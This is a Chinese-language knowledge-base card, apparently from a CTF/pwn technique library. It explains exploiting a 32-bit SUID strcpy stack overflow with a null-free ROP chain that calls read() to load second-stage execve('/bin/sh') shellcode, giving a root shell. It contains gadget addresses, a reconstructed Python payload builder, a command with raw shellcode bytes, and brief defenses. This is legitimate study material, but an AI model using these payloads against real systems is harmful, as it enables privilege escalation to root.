---
id: binary-pwn-stack-strcpy-nul-free-read-second-stage-shellcode-rop
title: strcpy 栈溢出 argv 载荷不能含空字节：null-free ROP 调 read(0,buf,n) 从 stdin 读入 execve shellcode 再跳转
type: scenario
domain: binary
path: binary/pwn/stack
technique: strcpy-argv-null-free-rop-read-stdin-second-stage-shellcode
tags:
- pwn
- stack-overflow
- rop
- i386
- suid
- strcpy
- null-free
- null-byte-constraint
- read
- second-stage
- shellcode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:35:15+08:00'
  notes: 已对照原文与截图核对：disas main 显示 main+46 调 strcpy@plt 0x8051160（dst=esp+0x10, src=argv[1]），pattern offset 44、ropshell gadget 清单（call eax 0x08048197、pop eax;ret 0x080a81d6、push esp;ret 0x0804eea0 等）与原文截图一致；二阶段 read 思路、运行命令及 euid=0 结果与原文一致；原文未贴 exp 源码，PoC 为重组骨架（卡中已注明）。未实机复现。
url: /docs/binary/pwn/stack/binary-pwn-stack-strcpy-nul-free-read-second-stage-shellcode-rop/
draft: false
kb_aliases:
- strcpy 空字节受限 ROP
- argv strcpy 溢出 null-free
- read 读二阶段 shellcode
- 空字节截断 只能用无零地址 gadget
- strcpy 溢出用 read 替代拷贝
- ropshell gadget 清单 null-free
---

## 一句话结论

SUID 32 位程序把 `argv[1]` 经 `strcpy` 拷进栈上小缓冲（offset 44 覆盖 EIP）；`strcpy` 遇 `\x00` 截断，载荷里所有 gadget/地址都不能含空字节。改用地址中无零字节的 gadget（`pop eax; ret`、`call eax`、`push esp; ret` 等）拼 null-free ROP，先调 `read(0, buf, n)` 从 stdin 读入二阶段 `execve("/bin/sh")` shellcode，再跳过去执行，拿到 euid=0 的 shell。

## 原理

- **溢出点**：main+46 调 `strcpy(esp+0x10, argv[1])`（strcpy@plt 0x8051160），500 字节 pattern 得 EIP 偏移 44。
- **与 gets 型溢出的关键差别**：gets 从 stdin 读、可含任意字节；strcpy 从 argv（C 字符串）拷，遇第一个 `\x00` 就停。32 位地址的小端表示常带零字节（如页对齐地址 `0x080ca000` 写作 `00 a0 0c 08`），因此不仅内嵌 shellcode，连这类地址都不能出现在载荷里——这是空字节受限 ROP 的核心约束。
- **两条应对**：
  1. 只挑地址字节全非零的 gadget 与函数地址（文章用 ropshell.com 的 gadget 清单，所列地址均 null-free）。
  2. 把 shellcode 的输入通道从 argv 换成 stdin：ROP 链调 `read(0, buf, n)` 读第二段数据，再用 `jmp eax` / `jmp esp` / `push esp; ret` 之类 gadget 跳过去。
- **调用 read 的手法**：`pop eax; ret` 把 read 地址装入 eax，`call eax` 发起调用（cdecl 参数紧跟返回地址之后）；若 read@plt 地址本身 null-free 也可直接 ret 到它。
- **二阶段**：运行时用 `python -c "print \"<execve /bin/sh shellcode>\"; cat" | ./level2 "$(python ./exp.py)"` 把 shellcode 从 stdin 灌入。
- **SUID**：程序带 SUID 位，shell 的 euid=0，直接 `cat flag`。

## 触发条件

- SUID 32 位二进制，`argv[1]` 经 `strcpy`（或同类 C 字符串拷贝）写入固定大小栈缓冲，偏移已知；
- 溢出载荷需经 argv / 命令行传入，无法携带 `\x00`；
- 二进制地址空间存在 null-free 的可用 gadget（或 read@plt 等函数地址）；
- 进程 stdin 可控（管道/交互）以送入二阶段数据；
- SUID 后能读目标文件（flag 属 root）。

## 利用步骤

1. 以低权用户登录，运行二进制：提示传入字符串参数并回显（说明参数取自 argv）。
2. gdb `disas main`（intel 语法）：main+46 `strcpy` 到栈上缓冲，`strcpy@plt` 0x8051160。
3. `pattern 500` 作为 argv[1] → EIP=0x41414641 → offset 44。
4. 确认约束：二进制用 strcpy 而非 gets，载荷不能含 `\x00`。打开 ropshell.com 的 gadget 清单，挑 null-free gadget：
   - `call eax` 0x08048197、`call ebx` 0x0806a853、`call ecx` 0x0805fc64、`call edx` 0x080481d4、`call esi` 0x0806a627
   - `push esp; ret` 0x0804eea0、`jmp eax` 0x08049477、`jmp ecx` 0x080a642c、`jmp edx` 0x0808402f、`jmp edi` 0x080aa2fd
   - `pop eax; ret` 0x080a81d6
   - `movzx eax,[ecx]; pop ebp; ret` 0x0806893c、`mov eax,[edx+0x4c]; ret` 0x080a8150、`mov eax,[ebp+8]; pop ebp; ret` 0x080499f3、`mov eax,[edx]; add esp,8; pop ebx; ret` 0x080a8c40、`mov eax,[ecx+8]; sub eax,edx; pop ebp; ret` 0x080649a4
5. 修改 level0 的 exp：插入上述 gadget，把 shellcode 由 argv 内嵌改为 `read(0, buf, n)` 从 stdin 读，再用 `jmp esp`/`call` 类 gadget 跳到读入缓冲。
6. 运行 `(python -c "print \"<execve /bin/sh 23 字节 shellcode>\"; cat" | ./level2 "$(python ./exp.py)")`，得 `euid=0(root)`。
7. `cat flag` 拿结果。

## PoC

原文未贴 level2 exp 源码，仅给出 ropshell gadget 截图与运行命令；按原文要素重组的载荷结构如下（字段顺序为该思路的示意）：

```python
from struct import pack
p32 = lambda x: pack('<I', x)

pad          = b"A" * 44
pop_eax      = 0x080a81d6   # pop eax; ret
call_eax     = 0x08048197   # call eax
push_esp_ret = 0x0804eea0   # push esp; ret == jmp esp
read_addr    = 0x0804xxxx   # read（plt 或 libc 固定地址），须无零字节
buf          = 0x080xxxxx   # 读入 shellcode 的缓冲，须无零字节且可执行（或先 mprotect 成 RWX）

payload  = pad
payload += p32(pop_eax) + p32(read_addr) + p32(call_eax)
payload += p32(push_esp_ret)          # read 的返回地址 -> 跳到栈/缓冲执行
payload += p32(0) + p32(buf) + p32(0x100)   # fd, buf, count
```

```bash
# 二阶段 shellcode 从 stdin 进入；argv[1] 为 python exp 生成的 null-free 载荷
(python -c 'print "\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"; cat' | ./level2 "$(python ./exp.py)")
# 随后 id 显示 euid=0(root)，cat flag 得结果
```

注意：具体 `read` 地址、缓冲地址与"读入后如何落入可执行区"（目标页 NX 状态下需先 mprotect，或读入栈再 `jmp esp`）原文未展开，需按实际 ELF 的 checksec 与段权限调整。

## 变体与关联

- **同为 NUL 受限栈溢出**：[[binary-pwn-rop-rsp-adjust-gadget-skip-null-constrained-overflow-region]]（strncpy 溢出不能带 NUL，用 add rsp 越过受限区）、[[binary-pwn-stack-strcpy-nul-truncated-partial-rip-call-rsp]]（64 位 strcpy 只能覆盖低 4 字节 RIP，call rsp 兜底）、[[binary-pwn-stack-strcpy-nul-bytewise-backward-rop-protobuf-login]]（借 NUL 终止符倒序逐 8 字节拼 ROP）。
- **二阶段读入后跳转**：[[binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode]]、[[binary-pwn-rop-mprotect-bss-rwx-read-shellcode]]、[[binary-pwn-stack-ret2shellcode-mprotect-bss-rwx-page]]、[[binary-pwn-stack-leave-ret-rwx-mmap-read-wrapper-shellcode-sendfile]]。
- **SUID 栈溢出同族**：[[binary-pwn-stack-suid-strcpy-ret2shellcode-nop-sled-root]]（无 NX 时直接 ret2shellcode；本篇则受 NUL 约束，经 read 喂二段）。
- **边界**：找不到 null-free 的 read 地址时，可用 `mov eax,[ecx]` 类 gadget 在运行时从内存取值/算术求得再 `call eax`；若另开 NX，还需先 mprotect（注意页对齐地址带 0x00，无法直接写入 argv 载荷，需借 gadget 计算）。

## 检测与防御

- 编译期：PIE + ASLR、stack canary、FORTIFY_SOURCE、Full RELRO；去掉 SUID 位。
- 代码层：argv 到固定栈缓冲禁用 strcpy/strcat/sprintf，改 strncpy/snprintf 并校验长度。
- 运行时：监控 argv 超长导致的段错误（可作攻击信号）；限制普通用户调用 SUID 程序的 argv 长度。
